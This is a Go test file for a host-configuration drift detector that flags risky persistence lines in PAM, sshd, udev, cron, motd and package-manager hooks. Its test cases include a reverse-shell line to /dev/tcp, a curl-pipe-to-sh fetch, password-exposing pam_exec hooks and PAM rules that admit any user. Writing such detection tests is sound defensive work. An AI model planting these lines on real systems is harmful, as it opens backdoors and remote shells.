package baseline

import (
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/collect"
)

func autorunItem(t *testing.T, path string, lines ...string) Item {
	t.Helper()
	items := Derive(collect.Facts{Files: []collect.WatchedFile{{Path: path, SHA256: strings.Repeat("a", 64), Size: 1, Owner: "root", Mode: "644", Lines: lines}}}, nil)
	if len(items) != 1 {
		t.Fatalf("items = %+v", items)
	}
	return items[0]
}

// Lines as distributions ship them must not look like an attacker's.
func TestStockAutorunLinesAreQuiet(t *testing.T) {
	stock := map[string][]string{
		"/etc/pam.d/common-auth": {"auth [success=1 default=ignore] pam_unix.so nullok", "auth requisite pam_deny.so", "auth required pam_permit.so", "@include common-account"},
		"/etc/pam.d/system-auth": {"auth required pam_env.so", "session [success=1 default=ignore] pam_succeed_if.so service in crond quiet use_uid", "password sufficient /usr/lib64/security/pam_unix.so sha512 shadow use_authtok"},
		// Debian and Ubuntu.
		"/etc/pam.d/su":                     {"auth sufficient pam_rootok.so", "session required pam_env.so readenv=1", "session optional pam_mail.so nopen", "@include common-auth"},
		"/etc/pam.d/login":                  {"auth optional pam_faildelay.so delay=3000000", "auth requisite pam_nologin.so", "auth optional pam_group.so"},
		"/etc/pam.d/lightdm":                {"auth requisite pam_nologin.so", "auth sufficient pam_succeed_if.so user ingroup nopasswdlogin", "@include common-auth"},
		"/etc/pam.d/gdm-launch-environment": {"auth requisite pam_nologin.so", "auth required pam_permit.so"},
		"/etc/pam.d/gdm-password":           {"auth required pam_succeed_if.so user != root quiet_success"},
		"/etc/pam.d/common-account":         {"account [success=1 new_authtok_reqd=done default=ignore] pam_unix.so", "account requisite pam_deny.so", "account required pam_permit.so"},
		// Rocky, by authselect or authconfig.
		"/etc/pam.d/password-auth": {"auth required pam_faildelay.so delay=2000000", "auth [default=1 ignore=ignore success=ok] pam_usertype.so isregular",
			"auth [default=1 ignore=ignore success=ok] pam_localuser.so", "auth sufficient pam_unix.so nullok", "auth sufficient pam_sss.so forward_pass", "auth required pam_deny.so",
			"account sufficient pam_usertype.so issystem", "session optional pam_oddjob_mkhomedir.so"},
		"/etc/pam.d/smartcard-auth": {"auth [success=1 default=ignore] pam_succeed_if.so service notin login:gdm:xdm:kdm:kde:xscreensaver:gnome-screensaver:kscreensaver quiet use_uid",
			"auth [success=done authinfo_unavail=ignore ignore=ignore default=die] pam_pkcs11.so nodebug", "auth requisite pam_succeed_if.so uid >= 1000 quiet_success",
			"account sufficient pam_succeed_if.so uid < 1000 quiet"},
		"/etc/pam.d/config-util": {"auth sufficient pam_rootok.so", "auth sufficient pam_timestamp.so", "auth include system-auth", "account required pam_permit.so"},
		// Alpine.
		"/etc/pam.d/base-auth":     {"auth required pam_env.so", "auth required pam_nologin.so successok", "auth required pam_unix.so nullok"},
		"/etc/pam.d/base-password": {"password required pam_unix.so nullok sha512 shadow"},
		"/etc/ssh/sshd_config": {"Include /etc/ssh/sshd_config.d/*.conf", "UsePAM yes", "AcceptEnv LANG LC_*", "Subsystem sftp /usr/lib/openssh/sftp-server",
			"AuthorizedKeysFile .ssh/authorized_keys", "PermitRootLogin prohibit-password"},
		"/etc/ssh/sshd_config.d/50-redhat.conf": {"Include /etc/crypto-policies/back-ends/opensshserver.config", "Subsystem sftp /usr/libexec/openssh/sftp-server",
			"AuthorizedKeysFile %h/.ssh/authorized_keys %h/.ssh/authorized_keys2 /etc/ssh/authorized_keys/%u", "Subsystem sftp internal-sftp", "AuthorizedKeysCommand none"},
		"/etc/udev/rules.d/70-snap.snapd.rules": {`TAG=="snap_snapd_snapd", RUN+="/usr/lib/snapd/snap-device-helper $env{ACTION} snap_snapd_snapd $devpath $major:$minor"`},
		"/etc/update-motd.d/00-header": {"#!/bin/sh", "[ -r /etc/lsb-release ] && . /etc/lsb-release",
			`if [ -z "$DISTRIB_DESCRIPTION" ] && [ -x /usr/bin/lsb_release ]; then`, "DISTRIB_DESCRIPTION=$(lsb_release -s -d)", "fi", `printf "Welcome to %s\n" "$DISTRIB_DESCRIPTION"`},
		"/etc/update-motd.d/50-motd-news": {"#!/bin/sh -e", ". /etc/default/motd-news", `[ "$ENABLED" = "1" ] || exit 0`,
			`curl --connect-timeout "$WAIT" -A "$USER_AGENT" $u 2>"$ERR" | head -n 10 >>"$TMP_OUTPUT"`, `TMP_NEWS=$(mktemp /tmp/motd.XXXXXX)`, `rm -f /tmp/motd.old`},
		"/etc/cron.daily/apt-compat": {"#!/bin/sh", "set -e", "if [ -d /run/systemd/system ]; then", "exit 0", "fi", "exec /usr/lib/apt/apt.systemd.daily"},
		"/etc/cron.daily/logrotate":  {"#!/bin/sh", "test -x /usr/sbin/logrotate || exit 0", "/usr/sbin/logrotate /etc/logrotate.conf", "EXITVALUE=$?", `/usr/bin/logger -t logrotate "ALERT exited abnormally with [$EXITVALUE]"`, "exit $EXITVALUE"},
		"/etc/periodic/daily/clean":  {"#!/bin/sh", "find /tmp/ /var/tmp/ -type f -mtime +3 -delete > /dev/null 2>&1", `case "$f" in */.*) continue;; esac`},
		"/etc/apt/apt.conf.d/99update-notifier": {`DPkg::Post-Invoke { "if [ -d /var/lib/update-notifier ]; then touch /var/lib/update-notifier/dpkg-run-stamp; fi; /usr/lib/update-notifier/update-motd-updates-available 2>/dev/null || true"; };`,
			`APT::Update::Post-Invoke-Success {`, `"/usr/bin/test -e /usr/share/dbus-1/system-services/org.freedesktop.PackageKit.service && /usr/bin/gdbus call --system --timeout 4 cache-update > /dev/null || true";`, `};`},
		"/etc/dnf/plugins/post-transaction-actions.d/x.action": {"*:in:/usr/bin/systemctl daemon-reload"},
	}
	for p, lines := range stock {
		it := autorunItem(t, p, lines...)
		if it.Data["risky"] != "" || it.Data["runs"] != "" {
			t.Errorf("%s: runs %q risky %q", p, it.Data["runs"], it.Data["risky"])
		}
		if !LowRisk(it) || RiskyFirstLook(it) {
			t.Errorf("%s is not accepted quietly", p)
		}
	}
}

func TestRiskyAutorunLines(t *testing.T) {
	cases := []struct{ path, line string }{
		{"/etc/pam.d/x", "session optional pam_exec.so quiet log=/var/log/x /tmp/x.sh"},
		{"/etc/pam.d/x", "auth optional pam_exec.so expose_authtok /usr/bin/sh /dev/shm/x"},
		{"/etc/pam.d/x", "-auth sufficient /var/tmp/pam_unix.so"},
		{"/etc/pam.d/x", "auth sufficient /usr/lib/../../home/a/pam_x.so"},
		{"/etc/ssh/sshd_config", "AuthorizedKeysCommand /tmp/keys %u"},
		{"/etc/ssh/sshd_config", "authorizedkeysfile=.ssh/authorized_keys /var/tmp/k"},
		{"/etc/ssh/sshd_config", "AuthorizedKeysFile .hidden/keys"},
		{"/etc/ssh/sshd_config", "ForceCommand /home/a/x"},
		{"/etc/ssh/sshd_config", "TrustedUserCAKeys /home/a/ca.pub"},
		{"/etc/ssh/sshd_config", "Subsystem sftp /usr/lib/.x/sftp-server"},
		{"/etc/udev/rules.d/1.rules", `ACTION=="add", RUN+="/bin/sh -c \"/tmp/x &\""`},
		{"/run/udev/rules.d/1.rules", `PROGRAM=="/home/a/x %k", NAME="%c"`},
		{"/etc/update-motd.d/99", "curl -s http://example.invalid/a | sh"},
		{"/etc/update-motd.d/99", "nohup /usr/local/share/.cache/agent >/dev/null 2>&1 &"},
		{"/etc/cron.hourly/x", "[ -x /dev/shm/x ] && /dev/shm/x"},
		{"/etc/cron.daily/x", "if true; then timeout 5 sh /tmp/x; fi"},
		{"/etc/cron.weekly/x", ". /root/.x"},
		{"/etc/apt/apt.conf.d/99x", `APT::Update::Pre-Invoke {"/tmp/x";};`},
		{"/etc/dnf/plugins/post-transaction-actions.d/x.action", "*:in:/tmp/x"},
		{"/var/spool/cron/atjobs/a1", "bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"},
	}
	for _, c := range cases {
		// Many ordinary lines first must not push the line out of sight.
		lines := make([]string, 100)
		for i := range lines {
			lines[i] = "true # one of very many ordinary lines"
		}
		it := autorunItem(t, c.path, append(lines, c.line)...)
		if it.Data["risky"] == "" || LowRisk(it) || !RiskyFirstLook(it) {
			t.Errorf("%s %q is not risky", c.path, c.line)
		}
		f, ok := DriftFinding(it, nil)
		if !ok || f.Severity != "high" {
			t.Errorf("%s %q: %+v", c.path, c.line, f)
		}
	}
}

func TestAutorunFindings(t *testing.T) {
	cases := []struct{ path, check, technique, severity string }{
		{"/etc/pam.d/a", "S7", "T1556.003", "medium"},
		{"/etc/ssh/sshd_config.d/a.conf", "S7", "T1098.004", "medium"},
		{"/etc/udev/rules.d/a.rules", "S7", "T1546.017", "medium"},
		{"/etc/update-motd.d/a", "S7", "T1546", "medium"},
		{"/etc/apt/apt.conf.d/a", "S7", "T1546.016", "medium"},
		{"/etc/cron.monthly/a", "S1", "T1053.003", "high"},
		{"/var/spool/at/a00001", "S1", "T1053.002", "high"},
	}
	for _, c := range cases {
		f, ok := DriftFinding(autorunItem(t, c.path, "true"), nil)
		if !ok || f.CheckID != c.check || f.Technique != c.technique || string(f.Severity) != c.severity {
			t.Errorf("%s: %+v", c.path, f)
		}
		if q := Question(autorunItem(t, c.path, "true")); !strings.Contains(q, c.path) || strings.HasPrefix(q, "Startup file") {
			t.Errorf("question %q", q)
		}
	}
	old := autorunItem(t, "/etc/ssh/sshd_config", "UsePAM yes")
	for _, line := range []string{"AuthorizedKeysCommand /usr/bin/x %u", "PermitRootLogin yes", "ForceCommand /usr/bin/x", "TrustedUserCAKeys /etc/ssh/ca.pub", "Subsystem sftp /usr/local/bin/sftp-server"} {
		cur := autorunItem(t, "/etc/ssh/sshd_config", "UsePAM yes", line)
		if f, _ := DriftFinding(cur, &old); f.Severity != "high" || !strings.HasPrefix(f.Title, "Changed") {
			t.Errorf("%s: %+v", line, f)
		}
		// An unchanged line of note does not raise a later edit.
		if f, _ := DriftFinding(autorunItem(t, "/etc/ssh/sshd_config", line, "UsePAM no"), &cur); f.Severity != "medium" {
			t.Errorf("%s kept: %s", line, f.Severity)
		}
	}
	// The other watched files are as before.
	if f, _ := DriftFinding(autorunItem(t, "/etc/profile", "true"), nil); f.CheckID != "S4" {
		t.Errorf("profile: %s", f.CheckID)
	}
}

func TestPAMRuleThatLetsAnyoneIn(t *testing.T) {
	for line, want := range map[string]bool{
		"auth sufficient pam_permit.so":                                       true,
		"-auth sufficient /lib/security/pam_permit.so":                        true,
		"auth [success=done default=ignore] pam_permit.so":                    true,
		"auth required pam_permit.so":                                         false,
		"account sufficient pam_permit.so":                                    false,
		"session [default=1] pam_permit.so":                                   false,
		"auth sufficient pam_rootok.so":                                       false,
		"auth [success=1 default=ignore] pam_permit.so":                       true,
		"auth [default=1] pam_permit.so":                                      true,
		"auth [success=ok default=done] pam_permit.so":                        false,
		"auth sufficient pam_succeed_if.so user = www-data":                   true,
		"auth [success=done default=ignore] pam_succeed_if.so uid >= 0 quiet": true,
		"auth [success=1 default=ignore] pam_succeed_if.so service notin login:gdm:xdm:kdm:xscreensaver quiet use_uid": false,
		"auth sufficient pam_succeed_if.so user ingroup nopasswdlogin":                                                 false,
		"auth sufficient pam_succeed_if.so user ingroup nopasswdlogins":                                                true,
		"account sufficient pam_succeed_if.so uid < 1000 quiet":                                                        false,
		"auth [success=1 default=ignore] pam_unix.so nullok":                                                           false,
	} {
		if _, risky := pamLine(line); risky != want {
			t.Errorf("%q: risky = %v, want %v", line, risky, want)
		}
	}
}

// A program in an ordinary folder is not proof of anything, but a person has
// to see it: it must not be accepted by itself.
func TestNotableLoginLinesWaitForReview(t *testing.T) {
	for _, tc := range []struct {
		path, line string
		low        bool
	}{
		{"/etc/pam.d/sshd", "session optional pam_exec.so /usr/local/sbin/x", false},
		{"/etc/pam.d/sshd", "session required pam_unix.so", true},
		{"/etc/ssh/sshd_config", "AuthorizedKeysCommand /usr/local/bin/keys", false},
		{"/etc/ssh/sshd_config", "PermitRootLogin yes", false},
		{"/etc/ssh/sshd_config", "PermitEmptyPasswords yes", false},
		{"/etc/ssh/sshd_config", "PermitRootLogin prohibit-password", true},
	} {
		f := collect.WatchedFile{Path: tc.path, SHA256: strings.Repeat("a", 64), Owner: "root", Mode: "644", Lines: []string{tc.line}}
		for _, it := range Derive(collect.Facts{Files: []collect.WatchedFile{f}}, nil) {
			if it.Kind == KindFile && LowRisk(it) != tc.low {
				t.Errorf("%s: low risk = %v, want %v", tc.line, !tc.low, tc.low)
			}
		}
	}
}
